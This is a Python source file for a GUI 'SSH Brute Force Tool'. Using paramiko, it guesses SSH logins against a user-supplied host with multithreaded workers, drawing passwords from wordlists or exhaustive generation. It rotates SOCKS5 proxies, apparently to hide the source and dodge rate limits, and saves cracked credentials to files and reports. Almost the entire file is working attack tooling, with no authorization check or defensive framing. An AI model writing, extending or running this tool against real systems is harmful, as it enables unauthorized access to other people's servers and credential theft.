import tkinter as tk
from tkinter import filedialog, scrolledtext, ttk, messagebox
import threading
from queue import Queue, Empty
import paramiko
import socks
import socket
import time
import os
import sys
import itertools
import string
from concurrent.futures import ThreadPoolExecutor
import contextlib
from colorama import init, Fore
import json
import csv
from datetime import datetime

# Colorama init
init()
GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
BLUE = Fore.BLUE

@contextlib.contextmanager
def suppress_stderr():
    with open(os.devnull, 'w') as devnull:
        old_stderr = sys.stderr
        sys.stderr = devnull
        try:
            yield
        finally:
            sys.stderr = old_stderr

def load_lines(file_path):
    with open(file_path, 'r') as f:
        return f.read().splitlines()

def generate_passwords(min_len, max_len, chars):
    for length in range(min_len, max_len + 1):
        for p in itertools.product(chars, repeat=length):
            yield ''.join(p)

def try_ssh_login(hostname, username, password, log_callback, success_callback, proxy=None, retry_count=3, retry_delay=5):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        with suppress_stderr():
            if proxy:
                proxy_host, proxy_port = proxy.split(":")
                sock = socks.socksocket()
                sock.set_proxy(socks.SOCKS5, proxy_host, int(proxy_port))
                sock.connect((hostname, 22))
                transport = paramiko.Transport(sock)
                transport.connect(username=username, password=password)
                client._transport = transport
            else:
                client.connect(hostname=hostname, username=username, password=password, timeout=3)

        log_callback(f"[+] Success: {username}@{hostname}:{password}")
        success_callback(username, hostname, password)
        return True
    except paramiko.AuthenticationException:
        log_callback(f"[-] Invalid: {username}:{password}")
    except (socket.timeout, paramiko.SSHException) as e:
        if retry_count > 0:
            log_callback(f"[*] Retry ({username}): {str(e)}")
            time.sleep(retry_delay)
            return try_ssh_login(hostname, username, password, log_callback, success_callback, proxy, retry_count - 1, retry_delay * 2)
        else:
            log_callback(f"[!] Gave up on {username}:{password}")
    except Exception as e:
        log_callback(f"[!] Error: {e}")
    return False

class SSHBruteGUI:
    def __init__(self, master):
        self.master = master
        master.title("SSH Brute Force Tool")
        self.running = False
        self.thread_pool = None
        self.logs = []
        self.successes = []
        self.failures = []
        self.setup_gui()

    def setup_gui(self):
        self.host_entry = self.add_labeled_entry("Host IP/Domain:", 0)
        self.user_file = self.add_file_selector("User List File:", 1)
        self.proxy_file = self.add_file_selector("SOCKS5 Proxy File (Optional):", 2)

        tk.Label(self.master, text="Password Mode:").grid(row=3, column=0, sticky="e")
        self.pass_mode = tk.StringVar(value="file")
        tk.Radiobutton(self.master, text="Passlist File", variable=self.pass_mode, value="file", command=self.toggle_pass_mode).grid(row=3, column=1, sticky="w")
        tk.Radiobutton(self.master, text="Generate", variable=self.pass_mode, value="generate", command=self.toggle_pass_mode).grid(row=3, column=2, sticky="w")

        self.pass_file = self.add_file_selector("Password List File:", 4)

        self.pass_gen_frame = tk.Frame(self.master)
        tk.Label(self.pass_gen_frame, text="Min Len:").grid(row=0, column=0)
        self.min_len_entry = tk.Entry(self.pass_gen_frame, width=5)
        self.min_len_entry.insert(0, "1")
        self.min_len_entry.grid(row=0, column=1)
        tk.Label(self.pass_gen_frame, text="Max Len:").grid(row=0, column=2)
        self.max_len_entry = tk.Entry(self.pass_gen_frame, width=5)
        self.max_len_entry.insert(0, "3")
        self.max_len_entry.grid(row=0, column=3)
        tk.Label(self.pass_gen_frame, text="Chars:").grid(row=0, column=4)
        self.char_entry = tk.Entry(self.pass_gen_frame, width=20)
        self.char_entry.insert(0, string.ascii_lowercase + string.digits)
        self.char_entry.grid(row=0, column=5)
        self.pass_gen_frame.grid(row=5, column=0, columnspan=3, sticky="w")
        self.pass_gen_frame.grid_remove()

        tk.Label(self.master, text="Threads:").grid(row=6, column=0, sticky="e")
        self.thread_spin = tk.Spinbox(self.master, from_=1, to=100)
        self.thread_spin.grid(row=6, column=1, sticky="w")

        self.start_button = tk.Button(self.master, text="Start", command=self.start_attack)
        self.start_button.grid(row=7, column=0, sticky="ew")
        self.stop_button = tk.Button(self.master, text="Stop", command=self.stop_attack)
        self.stop_button.grid(row=7, column=1, sticky="ew")

        self.progress = ttk.Progressbar(self.master, mode="determinate")
        self.progress.grid(row=8, column=0, columnspan=3, sticky="ew", padx=5, pady=5)

        self.log_area = scrolledtext.ScrolledText(self.master, height=20)
        self.log_area.grid(row=9, column=0, columnspan=3, padx=5, pady=5, sticky="nsew")

        self.master.grid_rowconfigure(9, weight=1)
        self.master.grid_columnconfigure(1, weight=1)

    def toggle_pass_mode(self):
        if self.pass_mode.get() == "generate":
            self.pass_file.config(state="disabled")
            self.pass_gen_frame.grid()
        else:
            self.pass_file.config(state="normal")
            self.pass_gen_frame.grid_remove()

    def add_labeled_entry(self, label, row):
        tk.Label(self.master, text=label).grid(row=row, column=0, sticky="e")
        entry = tk.Entry(self.master, width=40)
        entry.grid(row=row, column=1, columnspan=2, sticky="w")
        return entry

    def add_file_selector(self, label, row):
        tk.Label(self.master, text=label).grid(row=row, column=0, sticky="e")
        entry = tk.Entry(self.master, width=30)
        entry.grid(row=row, column=1, sticky="w")
        btn = tk.Button(self.master, text="Browse", command=lambda: entry.insert(0, filedialog.askopenfilename()))
        btn.grid(row=row, column=2)
        return entry

    def log(self, message):
        self.log_area.insert(tk.END, message + "\n")
        self.log_area.see(tk.END)
        self.logs.append(message)
        try:
            with open(os.path.join(self.log_dir, "attempts.log"), "a") as f:
                f.write(message + "\n")
        except Exception:
            pass

    def on_success(self, username, host, password):
        line = f"{username}@{host}:{password}"
        self.successes.append({"username": username, "host": host, "password": password, "status": "success"})
        with open("credentials.txt", "w") as f:
            f.write(line)
        with open(os.path.join(self.log_dir, "success.log"), "a") as f:
            f.write(line + "\n")
        self.log(f"[\u2713] Saved valid credential: {line}")
        messagebox.showinfo("Success", f"Found valid login:\n{line}")

    def prepare_queue(self, users, passwords):
        q = Queue()
        for user in users:
            for password in passwords:
                q.put((user, password))
        return q

    def worker(self, host, queue, stop_flag, proxies):
        proxy_cycle = itertools.cycle(proxies) if proxies else None
        while not stop_flag['found'] and not queue.empty():
            try:
                username, password = queue.get(timeout=1)
            except Empty:
                break
            if stop_flag['found']:
                break
            proxy = next(proxy_cycle) if proxy_cycle else None
            if try_ssh_login(host, username, password, self.log, self.on_success, proxy):
                stop_flag['found'] = True
            else:
                self.failures.append({"username": username, "host": host, "password": password, "status": "fail"})
                with open(os.path.join(self.log_dir, "failure.log"), "a") as f:
                    f.write(f"{username}@{host}:{password}\n")
            self.progress.step()
            queue.task_done()

    def start_attack(self):
        if self.running:
            return
        self.running = True
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            self.log_dir = os.path.join("logs", timestamp)
            os.makedirs(self.log_dir, exist_ok=True)

            host = self.host_entry.get().strip()
            userlist = load_lines(self.user_file.get())
            proxylist = load_lines(self.proxy_file.get()) if self.proxy_file.get() else []
            threads = int(self.thread_spin.get())

            if self.pass_mode.get() == "file":
                passlist = load_lines(self.pass_file.get())
            else:
                min_len = int(self.min_len_entry.get())
                max_len = int(self.max_len_entry.get())
                chars = self.char_entry.get()
                passlist = generate_passwords(min_len, max_len, chars)

            self.combo_queue = self.prepare_queue(userlist, passlist)
            self.progress["maximum"] = self.combo_queue.qsize()
            self.progress["value"] = 0
            self.stop_flag = {'found': False}

            self.log("[*] Starting brute-force...")
            self.thread_pool = ThreadPoolExecutor(max_workers=threads)
            for _ in range(threads):
                self.thread_pool.submit(self.worker, host, self.combo_queue, self.stop_flag, proxylist)
        except Exception as e:
            self.log(f"[!] Error: {e}")
            self.running = False

    def stop_attack(self):
        if not self.running:
            return
        self.stop_flag['found'] = True
        self.running = False
        self.log("[*] Attack stopped by user.")
        self.generate_reports()

    def generate_reports(self):
        try:
            data = self.successes + self.failures
            json_path = os.path.join(self.log_dir, "report.json")
            with open(json_path, "w") as jf:
                json.dump(data, jf, indent=2)
            csv_path = os.path.join(self.log_dir, "report.csv")
            with open(csv_path, "w", newline="") as cf:
                writer = csv.DictWriter(cf, fieldnames=["username", "host", "password", "status"])
                writer.writeheader()
                writer.writerows(data)
            self.log(f"[+] Reports saved to: {self.log_dir}")
        except Exception as e:
            self.log(f"[!] Failed to save report: {e}")

def main():
    root = tk.Tk()
    app = SSHBruteGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()
